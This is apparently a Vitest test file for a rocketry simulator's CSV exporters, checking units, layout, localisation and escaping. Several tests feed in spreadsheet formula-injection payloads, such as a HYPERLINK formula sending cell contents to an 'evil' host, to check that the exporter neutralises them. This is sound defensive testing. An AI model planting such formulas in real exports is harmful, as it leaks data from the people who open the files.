import { describe, it, expect } from 'vitest';
import {
  flightDataCsv,
  aeroTableCsv,
  flightEventsCsv,
  runTableCsv,
  motorGuideCsv,
  guideRunNotes,
  simpleGuideCsv,
} from '../../../src/services/exports/csvExport';
import type { GuideRow } from '../../../src/services/flight/motorGuide';
import type { SimpleGuideRow } from '../../../src/services/flight/simpleRocket';
import { METRIC_UNITS, IMPERIAL_UNITS, UNITS } from '../../../src/prefs/units';
import type { FlightResult, AeroSweep } from '../../../src/engine/types';
import en from '../../../src/i18n/locales/en.json';
import de from '../../../src/i18n/locales/de.json';
import { localeTranslator } from '../../testing/localeTranslator';

const tFor = (bundle: unknown) => {
  const base = localeTranslator(bundle);
  return (key: string, vars?: Record<string, unknown>): string => {
    const ctx = vars?.['context'];
    if (typeof ctx === 'string') {
      const own = base(`${key}_${ctx}`, vars);
      if (own !== `${key}_${ctx}`) return own;
    }
    return base(key, vars);
  };
};
const tEn = tFor(en);

const result = {
  series: {
    time: [0, 1],
    altitude: [0, 100],
    velocity: [0, 50],
    acceleration: [10, 20],
    mass: [0.05, 0.04], // kg → g ×1000
    thrust: [6, 0],
    drag: [0, 1],
    mach: [0, 0.3],
    stability: [1.5, 2.0],
    cpLocation: [0.223, 0.225], // m → cm ×100
    cgLocation: [0.2, 0.21], // m → cm ×100
    aoa: [0, Math.PI / 180], // rad → deg
  },
  events: [
    { type: 'BURNOUT', time: 1.0 },
    { type: 'APOGEE', time: 5.234 },
  ],
} as unknown as FlightResult;

const named = (c: { key: string }) =>
  (
    ({
      time: 'Time',
      altitude: 'Altitude',
      velocity: 'Velocity',
      mass: 'Mass',
      Px: 'East',
      Py: 'North',
    }) as Record<string, string>
  )[c.key] ?? c.key;

const opts = { columnName: named };

describe('flightDataCsv', () => {
  it('uses CRLF line endings and a trailing newline', () => {
    const csv = flightDataCsv(result, METRIC_UNITS, opts);
    expect(csv.includes('\r\n')).toBe(true);
    expect(csv.endsWith('\r\n')).toBe(true);
  });

  it('writes only the columns asked for, in column order', () => {
    const csv = flightDataCsv(result, METRIC_UNITS, {
      ...opts,
      columns: ['velocity', 'time'],
      fieldDescriptions: true,
      simDescription: false,
      flightEvents: false,
    });
    expect(csv.split('\r\n')[0]).toBe('# Time (s),Velocity (m/s)');
  });

  it('applies the chosen unit to every column', () => {
    const csv = flightDataCsv(result, METRIC_UNITS, {
      ...opts,
      columns: ['time', 'altitude', 'mass'],
      fieldDescriptions: true,
      simDescription: false,
      flightEvents: false,
      decimals: 1,
    });
    const rows = csv.split('\r\n');
    expect(rows[0]).toBe('# Time (s),Altitude (m),Mass (g)');
    expect(rows[1]).toBe('0.0,0.0,50.0');
  });

  it('honors the decimal places and exponential notation', () => {
    const body = (o: object) =>
      flightDataCsv(result, METRIC_UNITS, {
        ...opts,
        columns: ['altitude'],
        fieldDescriptions: true,
        simDescription: false,
        flightEvents: false,
        ...o,
      }).split('\r\n')[2];
    expect(body({ decimals: 1 })).toBe('100.0');
    expect(body({ decimals: 4 })).toBe('100.0000');
    expect(body({ decimals: 2, exponential: true })).toBe('1.00e+2');
  });

  it('writes the separator it was given', () => {
    const csv = flightDataCsv(result, METRIC_UNITS, {
      ...opts,
      columns: ['time', 'altitude'],
      separator: '\t',
      fieldDescriptions: true,
      simDescription: false,
      flightEvents: false,
    });
    expect(csv.split('\r\n')[0]).toBe('# Time (s)	Altitude (m)');
  });

  it('comments the simulation, the fields and the events, each on request', () => {
    const csv = flightDataCsv(result, METRIC_UNITS, { ...opts, columns: ['time'] }, 'Kept');
    const comments = csv.split('\r\n').filter((l) => l.startsWith('#'));
    expect(comments).toContain('# Simulation: Kept');
    expect(comments).toContain('# Time (s)');
    expect(comments).toContain('# Event BURNOUT occurred at t=1 seconds');
  });

  it('lays the file out as desktop does: one commented header, events among the rows at their time', () => {
    const csv = flightDataCsv(result, METRIC_UNITS, { ...opts, columns: ['time', 'altitude'] }, 'Kept');
    expect(csv.split('\r\n')).toEqual([
      '# Simulation: Kept',
      '# 2 data points written for 2 variables.',
      '#',
      '# Time (s),Altitude (m)',
      '0.000,0.000',
      '# Event BURNOUT occurred at t=1 seconds',
      '1.000,100.000',
      '# Event APOGEE occurred at t=5.234 seconds',
      '',
    ]);
  });

  it('writes no header row when field descriptions are off', () => {
    const csv = flightDataCsv(result, METRIC_UNITS, {
      ...opts,
      columns: ['time'],
      simDescription: false,
      fieldDescriptions: false,
      flightEvents: false,
    });
    expect(csv).toBe('0.000\r\n1.000\r\n');
  });

  it('writes no comments at all when none were asked for', () => {
    const csv = flightDataCsv(result, METRIC_UNITS, {
      ...opts,
      columns: ['time'],
      simDescription: false,
      fieldDescriptions: false,
      flightEvents: false,
    });
    expect(csv.split('\r\n').some((l) => l.startsWith('#'))).toBe(false);
  });

  it('uses the comment character it was given', () => {
    const csv = flightDataCsv(
      result,
      METRIC_UNITS,
      {
        ...opts,
        columns: ['time'],
        commentChar: '//',
        fieldDescriptions: false,
        flightEvents: false,
      },
      'Kept',
    );
    expect(csv.startsWith('// Simulation: Kept')).toBe(true);
  });

  it('renders a null or non-finite sample as an empty cell', () => {
    const r = {
      series: { time: [0, 1], altitude: [null, NaN] },
      events: [],
    } as unknown as FlightResult;
    const csv = flightDataCsv(r, METRIC_UNITS, {
      ...opts,
      columns: ['time', 'altitude'],
      simDescription: false,
      fieldDescriptions: true,
      flightEvents: false,
    });
    expect(csv.split('\r\n')[1]).toBe('0.000,');
  });

  it('offers the horizontal track, in the distance unit', () => {
    const drifted = { ...result, series: { ...result.series, Px: [0, 30], Py: [0, -40] } } as unknown as FlightResult;
    const csv = flightDataCsv(drifted, IMPERIAL_UNITS, {
      ...opts,
      columns: ['Px', 'Py'],
      decimals: 2,
      simDescription: false,
      fieldDescriptions: true,
      flightEvents: false,
    });
    const rows = csv.split('\r\n');
    expect(rows[0]).toBe('# East (ft),North (ft)');
    expect(rows[2]).toBe('98.43,-131.23');
  });

  it('writes air temperature as a reading, with the unit offset applied', () => {
    // Temperature has an offset: a multiplier alone would write 288.15 and 518.67.
    const r = { series: { time: [0], T: [288.15] }, events: [] } as unknown as FlightResult;
    const write = (units: typeof METRIC_UNITS) =>
      flightDataCsv(r, units, {
        ...opts,
        columns: ['time', 'T'],
        decimals: 2,
        simDescription: false,
        fieldDescriptions: true,
        flightEvents: false,
      }).split('\r\n');
    const metric = write(METRIC_UNITS);
    expect(metric[0]).toBe('# Time (s),T (°C)');
    expect(metric[1]).toBe('0.00,15.00');
    const imperial = write(IMPERIAL_UNITS);
    expect(imperial[0]).toBe('# Time (s),T (°F)');
    expect(imperial[1]).toBe('0.00,59.00');
  });
});

const sweep = {
  machs: [0.5],
  powerOff: { total: [0.5], friction: [0.1], pressure: [0.2], base: [0.2] },
  powerOn: { total: [0.6] },
  cp: [0.223],
  cna: [2.0],
  hasNozzle: true,
  components: [{ name: 'Nose[1],x', cd: [0.05] }],
} as unknown as AeroSweep;

describe('aeroTableCsv', () => {
  it('includes the Cd_powerOn column and sanitizes component header names', () => {
    const lines = aeroTableCsv(sweep, METRIC_UNITS).split('\r\n');
    expect(lines[0]).toBe('Mach,Cd,Cd_friction,Cd_pressure,Cd_base,Cd_powerOn,CP (cm),CNalpha (/rad),"Cd_Nose1,x"');
    expect(fields(lines[0]!)).toHaveLength(9);
    expect(lines[1]).toBe('0.500,0.5,0.1,0.2,0.2,0.6,22.3,2,0.05');
  });

  it('omits the Cd_powerOn column when there is no nozzle', () => {
    const noNozzle = { ...sweep, hasNozzle: false } as unknown as AeroSweep;
    const header = aeroTableCsv(noNozzle, METRIC_UNITS).split('\r\n')[0];
    expect(header!.includes('Cd_powerOn')).toBe(false);
  });

  it('keeps every heading distinct, from the fixed columns and from a numbered one', () => {
    const names = ['friction', 'A', 'A', 'A (2)'];
    const clash = {
      ...sweep,
      components: names.map((name) => ({ name, cd: [0.01] })),
    } as unknown as AeroSweep;
    const header = fields(aeroTableCsv(clash, METRIC_UNITS).split('\r\n')[0]!);
    expect(header.slice(-4)).toEqual(['Cd_friction (2)', 'Cd_A', 'Cd_A (2)', 'Cd_A (2) (2)']);
    expect(new Set(header).size).toBe(header.length);
  });

  it('converts the CP column and names the unit it used', () => {
    const lines = aeroTableCsv(sweep, IMPERIAL_UNITS).split('\r\n');
    expect(lines[0]!.includes('CP (in)')).toBe(true);
    expect(lines[1]!.split(',')[6]).toBe('8.779528');
  });
});

function fields(line: string): string[] {
  const out: string[] = [];
  let cur = '';
  let quoted = false;
  for (let i = 0; i < line.length; i++) {
    const c = line[i]!;
    if (quoted) {
      if (c !== '"') cur += c;
      else if (line[i + 1] === '"') {
        cur += '"';
        i++;
      } else quoted = false;
    } else if (c === '"') quoted = true;
    else if (c === ',') {
      out.push(cur);
      cur = '';
    } else cur += c;
  }
  out.push(cur);
  return out;
}

describe('flightEventsCsv', () => {
  const rows = [
    {
      key: '0:LAUNCHROD:0.3:0',
      type: 'LAUNCHROD',
      time: 0.3,
      branch: 0,
      branchName: 'Sustainer',
      altitude: 1.5,
      velocity: 20,
      stability: 1.8,
      twr: 12,
      aoa: Math.PI / 180, // rad → deg
      mach: 0.06,
      q: null,
      range: 0.25,
      delay: null,
      vertical: 19.9,
      horizontal: 2,
    },
    {
      key: '1:GROUND_HIT:40:1',
      type: 'GROUND_HIT',
      time: 40,
      branch: 1,
      branchName: '',
      source: 'Main',
      altitude: 0,
      velocity: 4.5,
      stability: null,
      twr: null,
      aoa: null,
      mach: null,
      q: null,
      range: 120,
      delay: null,
      vertical: -4.4,
      horizontal: 1,
    },
    {
      key: '0:EJECTION_CHARGE:9:2',
      type: 'EJECTION_CHARGE',
      time: 9,
      branch: 0,
      branchName: 'Sustainer',
      altitude: 300,
      velocity: 10,
      stability: null,
      twr: null,
      aoa: null,
      mach: null,
      q: null,
      range: 40,
      delay: 7,
      vertical: -10,
      horizontal: null,
    },
  ];
  const name = (r: { type: string }) =>
    r.type === 'LAUNCHROD' ? 'Rail departure' : r.type === 'EJECTION_CHARGE' ? 'Ejection charge' : 'Landing';
  const stage = (r: { branchName: string; branch: number }) => r.branchName || `Stage ${r.branch + 1}`;
  const csv = () => flightEventsCsv(rows, METRIC_UNITS, tEn, name, stage, 'C6 flight');

  it('writes every extra as its own column, blank where an event has none', () => {
    const lines = csv().trim().split('\r\n');
    expect(lines[0]).toBe('# Simulation: C6 flight');
    expect(lines[1]).toBe(
      'Time (s),Event,Source,Stage,Altitude (m),Velocity (m/s),Vertical velocity (m/s),Horizontal velocity (m/s),Range (m),Stability (cal),Thrust/weight,Angle of attack (°),Mach,Dynamic pressure (hPa),Delay (s)',
    );
    expect(lines[2]).toBe('0.300,"Rail departure",,"Sustainer",1.5,20,19.9,2,0.25,1.8,12,1,0.06,,');
    expect(lines[3]).toBe('40.000,"Landing","Main","Stage 2",0,4.5,-4.4,1,120,,,,,,');
    expect(lines[4]).toBe('9.000,"Ejection charge",,"Sustainer",300,10,-10,,40,,,,,,7.000');
  });

  it('converts to the given units, so an imperial file reads in feet', () => {
    const lines = flightEventsCsv(rows, IMPERIAL_UNITS, tEn, name, stage).trim().split('\r\n');
    expect(lines[0]).toContain('Altitude (ft)');
    expect(lines[1]!.split(',')[4]).toBe(String(Math.round((1.5 / 0.3048) * 1e6) / 1e6));
  });

  it('omits the title comment when there is no simulation name', () => {
    expect(flightEventsCsv(rows, METRIC_UNITS, tEn, name, stage).startsWith('Time (s),')).toBe(true);
  });

  it('writes its title and headers in the language of its cells', () => {
    const [title, head] = flightEventsCsv(rows, METRIC_UNITS, tFor(de), name, stage, 'C6').split('\r\n');
    expect(title).toBe(`# ${de.csv.head.simulationLine.replace('{{name}}', 'C6')}`);
    expect(head!.startsWith(`${de.csv.head.time} (s),${de.csv.head.event},${de.csv.head.source},`)).toBe(true);
    expect(head).not.toMatch(/Event|Altitude|Velocity/);
    expect(head).toContain(`${de.csv.head.stability} (${de.stability.caliber})`);
    expect(head).not.toContain('(cal)');
  });

  it('keeps a file-sourced simulation name in one cell of the title line', () => {
    const csvText = flightEventsCsv(rows, METRIC_UNITS, tEn, name, stage, 'x,=HYPERLINK("http://evil/?"&A1);=1\t=2');
    const title = csvText.split('\r\n')[0]!;
    expect(title).not.toMatch(/[,;\t]/);
    expect(fields(title)).toHaveLength(1);
  });

  it('quotes a name carrying a comma, so it cannot split the row', () => {
    const csvText = flightEventsCsv(
      [{ ...rows[0]!, branchName: 'Booster, lower' }],
      METRIC_UNITS,
      tEn,
      name,
      (r) => r.branchName,
    );
    const body = csvText.trim().split('\r\n')[1]!;
    expect(body).toContain('"Booster, lower"');
    expect(fields(body).length).toBe(15);
    expect(fields(body)[3]).toBe('Booster, lower');
  });

  // Excel and Sheets strip RFC-4180 quoting before evaluating, so quoting alone does not stop a formula.
  it('neutralizes a formula-triggering name rather than only quoting it', () => {
    const csvText = flightEventsCsv(
      [{ ...rows[0]!, source: '=HYPERLINK("http://evil/?"&A1,"Open")', branchName: '+1+1' }],
      METRIC_UNITS,
      tEn,
      name,
      (r) => r.branchName,
    );
    const body = csvText.trim().split('\r\n')[1]!;
    expect(fields(body)[2]).toBe('\'=HYPERLINK("http://evil/?"&A1,"Open")');
    expect(fields(body)[3]).toBe("'+1+1");
    expect(fields(body).length).toBe(15);
  });

  it('prefixes every trigger character, including a leading minus', () => {
    for (const bad of ['=cmd', '+1', '-1+1', '@SUM(A1)', '\tlead']) {
      const csvText = flightEventsCsv([{ ...rows[0]!, branchName: bad }], METRIC_UNITS, tEn, name, (r) => r.branchName);
      const cell = fields(csvText.trim().split('\r\n')[1]!)[3];
      expect(cell, bad).toBe(`'${bad}`);
    }
  });

  it('leaves an ordinary name untouched, prefix and all', () => {
    const csvText = flightEventsCsv(
      [{ ...rows[0]!, branchName: 'Booster' }],
      METRIC_UNITS,
      tEn,
      name,
      (r) => r.branchName,
    );
    expect(fields(csvText.trim().split('\r\n')[1]!)[3]).toBe('Booster');
  });
});

describe('runTableCsv', () => {
  const flown = {
    summary: {
      maxAltitude: 304.8,
      maxVelocity: 100,
      maxAcceleration: 50,
      maxMachNumber: 0.29,
      timeToApogee: 7.5,
      flightTime: 40,
      groundHitVelocity: 5,
      launchRodVelocity: 15,
      deploymentVelocity: 8,
      optimumDelay: 5,
    },
    events: [{ type: 'APOGEE', time: 7.5 }],
    series: { time: [0, 1], altitude: [0, 10], velocity: [0, 10], mach: [0, 0.1], aoa: [0, 0], dΦ: [0, -6.283185307] },
  } as unknown as FlightResult;

  it('writes one row per simulation, in the chosen units, headers naming them', () => {
    const csv = runTableCsv(
      [
        { name: 'C6', configuration: 'Estes C6-5', motors: 'Estes C6-5', status: 'Up to date', result: flown },
        { name: 'Never flown', configuration: 'D12', motors: 'Estes D12-5', status: 'Not run' },
      ],
      IMPERIAL_UNITS,
      tEn,
    );
    const [head, a, b] = csv.trimEnd().split('\r\n');
    expect(head).toContain('Apogee (ft)');
    expect(head).toContain('Max roll rate (r/s)');
    const cells = a!.split(',');
    expect(cells.slice(0, 4)).toEqual(['"C6"', '"Estes C6-5"', '"Estes C6-5"', '"Up to date"']);
    expect(Number(cells[4])).toBeCloseTo(1000, 6);
    expect(Number(cells[cells.length - 1])).toBeCloseTo(1, 6);
    expect(b!.startsWith('"Never flown","D12","Estes D12-5","Not run",')).toBe(true);
    expect(
      b!
        .split(',')
        .slice(4)
        .every((c) => c === ''),
    ).toBe(true);
  });

  it('keeps a name from becoming a spreadsheet formula', () => {
    const csv = runTableCsv(
      [{ name: '=HYPERLINK("x")', configuration: '', motors: '', status: '' }],
      METRIC_UNITS,
      tEn,
    );
    expect(csv.split('\r\n')[1]!.startsWith('"\'=HYPERLINK(""x"")"')).toBe(true);
  });

  it('writes its headers in the language of its cells', () => {
    const head = runTableCsv([], METRIC_UNITS, tFor(de), 'rail').split('\r\n')[0]!;
    expect(head.startsWith(`${de.csv.head.simulation},${de.csv.head.configuration},`)).toBe(true);
    expect(head).toContain(`${de.csv.head.exitVelocity_rail} (m/s)`);
    expect(head).not.toMatch(/Apogee|Max velocity|Configuration/);
  });

  it('writes max q·α in the pressure unit times the angle unit, for every pair', () => {
    const gusty = {
      ...flown,
      series: {
        ...flown.series,
        time: [0, 1, 2],
        ρ: [1.2, 1.2, 1.2],
        Vs: [340, 340, 340],
        mach: [0, 0.5, 0],
        aoa: [0, 0.1, 0],
      },
      events: [{ type: 'APOGEE', time: 7.5 }],
    } as unknown as FlightResult;
    const paRad = 0.5 * 1.2 * 170 * 170 * 0.1;
    for (const p of UNITS.pressure) {
      for (const a of UNITS.angle) {
        const units = { ...METRIC_UNITS, pressure: p.symbol, angle: a.symbol };
        const [head, line] = runTableCsv(
          [{ name: 'G', configuration: '', motors: '', status: '', result: gusty }],
          units,
          tEn,
        )
          .trimEnd()
          .split('\r\n');
        const heads = head!.split(',');
        const i = heads.indexOf(`${en.csv.head.maxQAlpha} (${p.symbol}·${a.symbol})`);
        expect(i, `${p.symbol}·${a.symbol}`).toBeGreaterThan(0);
        expect(Number(line!.split(',')[i])).toBeCloseTo(paRad / p.toSI / a.toSI, 4);
      }
    }
  });

  it("names the exit column after the design's launcher", () => {
    const head = (k: 'rail' | 'rod' | null) => runTableCsv([], METRIC_UNITS, tEn, k).split('\r\n')[0]!;
    expect(head('rail')).toContain('Rail exit velocity (m/s)');
    expect(head('rod')).toContain('Rod exit velocity (m/s)');
    expect(head(null)).toContain('Launcher exit velocity (m/s)');
  });
});

describe('motorGuideCsv', () => {
  const row = {
    key: 'k',
    motor: { designation: 'F67', impulse: 70, burn: 1.1, avgThrust: 63.6 },
    delay: 7,
    apogee: 304.8,
    maxVelocity: 100,
    maxAcceleration: 50,
    maxMach: 0.29,
    timeToApogee: 7.5,
    railExit: 15,
    railMargin: 1.8,
    railTwr: 9.2,
    deployVelocity: 8,
    landingVelocity: null as number | null,
    optimumDelay: 6.6,
    warnings: [],
    deployEvents: [],
  } as unknown as GuideRow;

  it('writes one row per motor, in the chosen units, headers naming them', () => {
    const csv = motorGuideCsv(
      [{ motor: 'F67W', manufacturer: 'AeroTech', delay: '7', status: 'Slow off the launcher', row }],
      IMPERIAL_UNITS,
      tEn,
    );
    const [head, line] = csv.trimEnd().split('\r\n');
    expect(
      head!.startsWith(
        'Motor,Manufacturer,Delay (s),Total impulse (lbf·s),Avg. thrust (lbf),Burn time (s),Optimum delay (s),Apogee (ft),',
      ),
    ).toBe(true);
    expect(head).toContain('Margin at exit (cal)');
    expect(head).toContain('Thrust/weight');
    const cells = line!.split(',');
    expect(cells.slice(0, 3)).toEqual(['"F67W"', '"AeroTech"', '"7"']);
    expect(Number(cells[3])).toBeCloseTo(70 / 4.4482216152605, 3);
    expect(Number(cells[4])).toBeCloseTo(63.6 / 4.4482216152605, 3);
    expect(cells.slice(5, 7)).toEqual(['1.1', '6.6']);
    expect(Number(cells[7])).toBeCloseTo(1000, 6);
    expect(cells[cells.length - 2]).toBe('');
    expect(cells[cells.length - 1]).toBe('"Slow off the launcher"');
  });

  it('marks a canceled run and lists the motors that did not fly, with why', () => {
    const lost = { designation: 'G80', manufacturer: 'AeroTech', impulse: 120, burn: 1.5, avgThrust: 80 } as never;
    const notes = guideRunNotes(
      { asked: 3, partial: true, rows: [row], failed: [{ motor: lost, reason: 'No curve' }] },
      tEn,
    );
    const csv = motorGuideCsv(
      [{ motor: 'F67W', manufacturer: 'AeroTech', delay: '7', status: 'OK', row }],
      METRIC_UNITS,
      tEn,
      null,
      notes,
    );
    const [note, head, flown, failed] = csv.trimEnd().split('\r\n');
    expect(note).toBe('# 1 of 3 motors flown before the guide was canceled.');
    expect(head!.startsWith('Motor,')).toBe(true);
    expect(flown!.startsWith('"F67W"')).toBe(true);
    const cells = failed!.split(',');
    expect(cells).toHaveLength(head!.split(',').length);
    expect(cells.slice(0, 3)).toEqual(['"G80"', '"AeroTech"', '""']);
    expect(Number(cells[3])).toBe(120);
    expect(cells.slice(5, -1).every((c) => c === '')).toBe(true);
    expect(cells[cells.length - 1]).toBe('"No curve"');
  });

  it('adds no note to a run that finished', () => {
    const notes = guideRunNotes({ asked: 1, partial: false, rows: [row], failed: [] }, tEn);
    const csv = motorGuideCsv([], METRIC_UNITS, tEn, null, notes);
    expect(csv.startsWith('Motor,')).toBe(true);
  });

  it('writes its headers in the language of its cells', () => {
    const head = motorGuideCsv([], METRIC_UNITS, tFor(de), 'rail').split('\r\n')[0]!;
    expect(head.startsWith(`${de.csv.head.motor},${de.csv.head.manufacturer},`)).toBe(true);
    expect(head).toContain(`${de.csv.head.exitVelocity_rail} (m/s)`);
  });
});

describe('simpleGuideCsv', () => {
  const figures = {
    railExit: 15,
    railTwr: 9.2,
    maxAcceleration: 50,
    burnoutTime: 1.6,
    burnoutAltitude: 40,
    apogee: 304.8,
    maxVelocity: 100,
    maxMach: 0.29,
    timeToApogee: 7.5,
    optimumDelay: 5.9,
    railStability: 1.8,
    deployVelocity: null as number | null,
    landingVelocity: null as number | null,
    flightTime: null as number | null,
  };
  const guideRow = (f: Partial<typeof figures>) =>
    ({
      key: 'k',
      motor: { designation: 'C6', impulse: 10, burn: 1.6, avgThrust: 6 },
      spec: { ejectionDelay: 5 },
      figures: { ...figures, ...f },
      nearest: 5,
    }) as unknown as SimpleGuideRow;
  const line = (f: Partial<typeof figures>) =>
    simpleGuideCsv(
      [{ motor: 'C6', manufacturer: 'Estes', delay: '5', status: '', row: guideRow(f) }],
      METRIC_UNITS,
      tEn,
    )
      .trimEnd()
      .split('\r\n');

  it('writes the climb, in the chosen units, under the design guide’s headings', () => {
    const [head, cells] = line({});
    expect(head!.startsWith('Motor,Manufacturer,Delay (s),Total impulse (N·s),')).toBe(true);
    expect(head).toContain('Apogee (m)');
    expect(head).toContain('Margin at exit (cal)');
    expect(cells!.split(',').slice(0, 3)).toEqual(['"C6"', '"Estes"', '"5"']);
  });

  it('writes the descent only for a guide flown under a parachute', () => {
    expect(line({})[0]).not.toContain('Landing velocity');
    const [head, cells] = line({ deployVelocity: 4, landingVelocity: 5.4, flightTime: 30 });
    expect(head).toContain('Deployment velocity (m/s),Landing velocity (m/s),Flight time (s),Status');
    expect(cells!.split(',').slice(-4)).toEqual(['4', '5.4', '30', '""']);
  });
});
